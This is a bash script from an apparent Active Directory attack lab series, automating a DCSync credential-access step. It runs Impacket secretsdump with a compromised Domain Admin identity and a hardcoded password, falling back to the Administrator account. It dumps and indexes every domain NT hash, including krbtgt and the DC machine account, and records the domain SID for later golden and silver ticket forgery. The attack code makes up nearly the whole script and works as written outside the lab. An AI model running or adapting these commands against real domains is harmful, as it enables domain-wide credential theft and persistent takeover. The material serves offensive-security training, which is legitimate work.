#!/usr/bin/env bash
# Lab 06 - DCSync: replicate the domain password database with the
# Domain Admin identity obtained in lab 05.
#
# Playbook: section 5 (credential access) - "DCSync".
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=../_lib.sh
source "$(dirname "$HERE")/_lib.sh"

LAB_ID="06"
LAB_SLUG="dcsync"
LAB_TITLE="DCSync: replicating the domain password database"
LAB_SECTIONS="5"
evidence_init "$HERE/evidence"
require_lab

CEO_PASS="Pwn3d!Ceo2026"
WORK="$HERE/work"
mkdir -p "$WORK"
rm -f "$WORK"/*.ntds 2>/dev/null || true

USED=""
{
  banner "6.0 Replicate the domain database"
  imp secretsdump "$DOMAIN/ceo:$CEO_PASS@$DC_IP" \
    -just-dc-ntlm -outputfile "$WORK/dcsync" 2>&1 || true
} | tee "$EVIDENCE/01-dcsync-ceo.txt"

if grep -qE 'krbtgt:[0-9]+:' "$WORK/dcsync.ntds" 2>/dev/null; then
  USED="LAB\\ceo (Domain Admin, obtained through the ACL abuse in lab 05)"
else
  echo
  echo "[!] ceo could not replicate - retrying with the built-in Administrator"
  echo "[!] (Samba ACL defaults differ from Windows; the evidence records which identity succeeded)"
  rm -f "$WORK/dcsync.ntds"
  imp secretsdump "$DOMAIN/Administrator:$ADMIN_PASS@$DC_IP" \
    -just-dc-ntlm -outputfile "$WORK/dcsync" 2>&1 | tee "$EVIDENCE/01b-dcsync-administrator.txt" || true
  USED="LAB\\Administrator (fallback: ceo replication was refused)"
fi
echo
echo "[*] DCSync identity: $USED"

DUMP="$WORK/dcsync.ntds"
if [ -f "$DUMP" ]; then
  cp "$DUMP" "$EVIDENCE/01-dcsync-dump.txt"
  echo "[*] raw dump copied to evidence/01-dcsync-dump.txt ($(wc -l < "$DUMP") lines)"
else
  echo "[!] no .ntds file produced"
fi

{
  banner "6.1 Index the replicated hashes"
  "$PYTHON" "$ROOT/tools/extract_hashes.py" \
    --ntds "$EVIDENCE/01-dcsync-dump.txt" --out "$EVIDENCE/02-hashes.json" \
    --require krbtgt,Administrator 2>&1 || true
} 2>&1 | tee "$EVIDENCE/02-hash-index.txt"

{
  banner "6.2 Domain identity for ticket forging"
  SID="$(domain_sid)"
  echo "domain SID: $SID"
  echo "$SID" > "$EVIDENCE/03-domain-sid.txt"
} 2>&1 | tee "$EVIDENCE/03-domain-identity.txt"

if grep -qE 'krbtgt:[0-9]+:' "$EVIDENCE/01-dcsync-dump.txt" 2>/dev/null; then
  check_pass "DCSync replicated the domain hashes" "$USED"
else
  check_fail "DCSync replicated the domain hashes" "no krbtgt hash in the replication output"
fi
if [ "$(json_get "$EVIDENCE/02-hashes.json" accounts.krbtgt.nt 2>/dev/null)" != "" ]; then
  check_pass "krbtgt NT hash captured" "enables golden tickets (lab 07)"
else
  check_fail "krbtgt NT hash captured" "krbtgt missing from the hash index"
fi
if [ "$(json_get "$EVIDENCE/02-hashes.json" accounts.Administrator.nt 2>/dev/null)" != "" ]; then
  check_pass "Administrator NT hash captured" "RID 500 recovered"
else
  check_fail "Administrator NT hash captured" "Administrator missing from the hash index"
fi
if [ "$(json_get "$EVIDENCE/02-hashes.json" 'accounts.DC01$.nt' 2>/dev/null)" != "" ]; then
  check_pass "DC machine account hash captured" "enables silver tickets (lab 08)"
else
  check_fail "DC machine account hash captured" "DC01\$ missing from the hash index"
fi

ACCOUNT_COUNT="$(json_get "$EVIDENCE/02-hashes.json" count 2>/dev/null)"
echo "[*] accounts indexed: ${ACCOUNT_COUNT:-0}"
if [ "${ACCOUNT_COUNT:-0}" -ge 8 ] 2>/dev/null; then
  check_pass "Full account database replicated" "${ACCOUNT_COUNT} accounts including machine accounts"
else
  check_fail "Full account database replicated" "only ${ACCOUNT_COUNT:-0} accounts indexed"
fi

if [ -n "$(cat "$EVIDENCE/03-domain-sid.txt" 2>/dev/null)" ]; then
  check_pass "Domain SID recorded" "$(cat "$EVIDENCE/03-domain-sid.txt")"
fi

finish_lab "Replicated every domain hash over DRSUAPI with a Domain Admin identity, including krbtgt and the DC machine account."
